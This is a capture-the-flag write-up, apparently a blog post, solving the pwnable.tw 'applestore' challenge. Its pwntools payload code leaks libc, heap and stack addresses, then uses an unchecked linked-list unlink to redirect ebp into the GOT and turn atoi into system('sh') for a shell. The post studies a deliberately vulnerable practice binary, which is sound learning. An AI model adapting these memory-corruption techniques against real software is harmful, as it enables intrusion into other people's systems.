+++
authors = ["Shengtuo Hu"]
title = "applestore"
description = "A pwnable.tw writeup: a cart item that lives on the stack, three leaks, and an unlink that moves ebp into the GOT, with a step-by-step memory trace."
date = 2026-12-23T22:00:00-08:00
draft = true
[taxonomies]
tags = ["pwnable.tw", "Reverse Engineering"]
[extra]
toc = false
+++

- applestore (200 pts): <https://pwnable.tw/challenge/#7>
- My exploit: <https://github.com/h1994st/pwnable/blob/main/pwnable.tw/applestore/exploit.py>

`applestore` is a small shopping cart, and the cart is a doubly linked list. The bug is that one of the items in the list is a local variable. In this writeup, we use this dangling item to leak libc, heap and stack addresses, and then use the unlink in `delete` to move `ebp` into the GOT.

## Overview

The challenge gives us a 32-bit binary and `libc_32.so.6` (glibc 2.23).

| Protection | Status  | What it means here                          |
| ---------- | ------- | ------------------------------------------- |
| RELRO      | Partial | the GOT is writable                         |
| Canary     | Yes     | a plain stack overflow would not be enough  |
| NX         | Yes     | no shellcode on the stack                   |
| PIE        | No      | the GOT and `myCart` are at fixed addresses |

The menu has five useful options: list the devices, `add`, `delete`, `cart` and `checkout`. Each item in the cart looks like this:

```c
struct item {
  char        *name;   // +0x0
  int          price;  // +0x4
  struct item *next;   // +0x8
  struct item *prev;   // +0xc
};

struct item myCart;    // 0x0804b068, a dummy head in .bss
```

`add` allocates an item with `malloc` and appends it to the list, `cart` walks the list and prints every item, and `delete` unlinks the item at the given index.

## The Bug

`checkout` has a hidden bonus. If the total is exactly $7174, it adds an "iPhone 8" for $1:

```c,name=checkout (decompiled)
struct item item;  // ebp-0x20, a local variable!

int total = cart();
if (total == 7174) {
  puts("*: iPhone 8 - $1");
  asprintf(&item.name, "%s", "iPhone 8");
  item.price = 1;
  insert(&item);
  total++;
}
```

The other items come from `malloc`, but this one is on the stack of `checkout`. After `checkout` returns, its address is still in the list.

To reach this path, we need a combination of prices that adds up to 7174. We can ask [Z3](https://github.com/Z3Prover/z3) to find one:

```python
from z3 import Ints, Solver, sat

prices = [199, 299, 499, 399, 199]  # device 1 to 5
counts = Ints("iphone6 iphone6_plus ipad_air2 ipad_mini3 ipod_touch")

s = Solver()
s.add([c >= 0 for c in counts])
s.add(sum(p * c for p, c in zip(prices, counts)) == 7174)

assert s.check() == sat
print(s.model())
```

> [!NOTE]
> The package name is `z3-solver`, not `z3`, which is an unrelated package on PyPI.

We can run the script without installing anything into the project:

```bash
uv run --no-project --with z3-solver python solve.py
```

Output:

```txt
[ipad_air2 = 0,
 iphone6 = 0,
 ipod_touch = 6,
 ipad_mini3 = 0,
 iphone6_plus = 20]
```

An iPod Touch and an iPhone 6 have the same price ($199), so I use six iPhone 6 and twenty iPhone 6 Plus ($299) instead: `199 * 6 + 299 * 20 = 7174`.

There are many other solutions, but all of them have exactly 26 items. Every price is one dollar less than a multiple of 100, so `n` items cost `100 * k - n`. To get 7174, `n` has to be 26 (126 items would already be too expensive). So, the item on the stack is always the 27th one. Note that, the heap offsets below are for my combination.

```python
for _ in range(6):
    add(1)
for _ in range(20):
    add(2)
checkout()
```

## Controlling the 27th Item

`handler` runs the menu loop and calls `add`, `delete`, `cart` and `checkout` from the same stack depth, so all of them have the same `ebp`. The item is at `ebp-0x20`. Meanwhile, `cart` and `delete` read our input into a buffer at `ebp-0x22`:

```c
char buf[0x16];       // ebp-0x22
my_read(buf, 0x15);
```

The buffer starts only two bytes below the item. `cart` just checks if `buf[0]` is `y`, and `delete` passes the buffer to `atoi`. Therefore, we can send `y\x00` or `2\x00` first, and the next 16 bytes exactly cover `name`, `price`, `next` and `prev`.

| Offset     | `checkout`   | `cart` / `delete` | What we send       |
| ---------- | ------------ | ----------------- | ------------------ |
| `ebp-0x22` |              | `buf[0:2]`        | `y\x00` or `2\x00` |
| `ebp-0x20` | `item.name`  | `buf[2:6]`        | fake `name`        |
| `ebp-0x1c` | `item.price` | `buf[6:10]`       | fake `price`       |
| `ebp-0x18` | `item.next`  | `buf[10:14]`      | fake `next`        |
| `ebp-0x14` | `item.prev`  | `buf[14:18]`      | fake `prev`        |
| `ebp-0xc`  | canary       | canary            | not reached        |

Note that, there is no overflow here. `my_read` reads at most `0x15` bytes, so the canary is never touched.

## Step by Step

Before going through the exploit, here is the whole process. Every value comes from one run under gdb, with ASLR off. Use the buttons, or the arrow keys after clicking one of them.

{{<trace src="trace.json" caption="The GOT, myCart, the heap items and the shared stack frame, one dword per row. The binary was loaded with the challenge's libc; the remote addresses are different, but the offsets are the same." />}}

## Leaking Addresses

The binary has no PIE, so we already know the addresses of the GOT and `myCart`. However, with ASLR, libc, the heap and the stack are at different addresses in every run. We need all three:

| Leak  | What we get             | Why we need it                                                |
| ----- | ----------------------- | ------------------------------------------------------------- |
| libc  | the address of `system` | to replace `atoi@got`                                         |
| stack | the shared `ebp`        | to overwrite the `ebp` saved by `delete`                      |
| heap  | the address of item 26  | to leak the stack: its `next` points to the item on the stack |

The heap address is not used in the final payloads. It is only a step to the stack address, so we have to call `cart` twice: the first call leaks libc and heap, and the second one leaks the stack.

`cart` prints each item with `printf("%d: %s - $%d\n", ...)`. If we control `name`, `%s` prints the bytes at any address we choose, until the first zero byte.

### libc and heap

```python
payload = b"y\x00" + p32(exe.got["puts"]) + p32(1) + p32(head_next_addr) + p32(1)
cart(payload=payload)

io.recvuntil(b"27: ")
leaked_puts = u32(io.recv(4))
libc.address = leaked_puts - libc.sym["puts"]

io.recvuntil(b"28: ")
leaked_heap = u32(io.recv(4)) - item1_heap_offset  # 0x490
```

This payload leaks two addresses at once:

1. `name` is `puts@got`, so item 27 prints the address of `puts`.
2. `next` is `&myCart.next` (`0x0804b070`), so `cart` continues to walk and takes this address as item 28. Its `name` is the value of `myCart.next`, i.e., the address of the first item. The first field of that item is its own `name` pointer, which is a heap address.

The `next` field of this fake item 28 is right after `myCart`. It is zero, so the walk stops there without a crash. The offset `0x490` is where the name string of the first item is, relative to the heap base.

### Stack

The 26th item is a normal heap item, and its `next` points to the item on the stack. We already know the heap base, so we can read this field. It is at offset `0x8b0`.

```python
payload = (
    b"y\x00"
    + p32(leaked_heap + item26_next_heap_offset)  # 0x8b0
    + p32(1)
    + p32(head_next_addr)
    + p32(1)
)
cart(payload=payload)

io.recvuntil(b"27: ")
leaked_ebp = u32(io.recv(4)) + 0x20
```

The item is at `ebp-0x20`, so adding `0x20` gives us the `ebp` shared by all these functions.

## Unlink

`delete` removes an item without any check:

```c,name=delete (decompiled)
struct item *next = cur->next;
struct item *prev = cur->prev;
if (prev) prev->next = next;  // *(prev + 0x8) = next
if (next) next->prev = prev;  // *(next + 0xc) = prev
```

We control both `next` and `prev`, so we have two writes. The first idea is to write `system` into `atoi@got`. However, it does not work: each pointer is not only a value, but also the target of the other write. If `next` is `system`, the second write goes to the code of libc, which is read-only, and the program crashes.

So, both pointers have to point to writable memory. Instead of the GOT, we overwrite the `ebp` saved by `delete`:

- `next = ebp - 0xc`, so that `next->prev` is exactly the saved `ebp`.
- `prev = asprintf@got + 0x22`, which is the new value of `ebp`.

The other write, `prev->next = next`, goes to `0x0804b066`. This is in `.bss` and covers a part of `myCart.name`, which nobody reads.

Before sending the payload, I delete the first item 25 times, so the item on the stack becomes item 2. The index then needs only one character, and `2\x00` fits in the two bytes before the item.

```python
for _ in range(25):
    delete(1)

payload = (
    b"2\x00"
    + p32(exe.got["puts"])
    + p32(1)
    + p32(leaked_ebp - 0xC)
    + p32(exe.got["asprintf"] + 0x22)
)
delete(2, payload=payload)
```

`delete` also prints the name of the removed item, so `name` has to be a readable address. Here, I use `puts@got` again.

## Getting a Shell

When `delete` returns, `leave` pops our value into `ebp`. The return address is not changed, so the program goes back to `handler` as usual. But `handler` also reads the menu choice into `ebp-0x22`, which is now `asprintf@got`:

```txt
ebp - 0x22 = (asprintf@got + 0x22) - 0x22 = asprintf@got
```

In other words, the next menu choice is written into the GOT. `atoi@got` is right after `asprintf@got`, and `handler` calls `atoi` on the same buffer immediately.

```python
payload = b"sh\x00\x00" + p32(libc.sym["system"])
io.sendlineafter(b"> ", payload)
```

The first four bytes replace `asprintf@got`, which we no longer need, with the string `sh`. The next four bytes replace `atoi@got` with `system`. Then, `atoi(buf)` becomes `system("sh")`, and we get a shell.

## References

- [xuanxuanblingbling's writeup of applestore](https://xuanxuanblingbling.github.io/ctf/pwn/2020/03/06/applestore/)
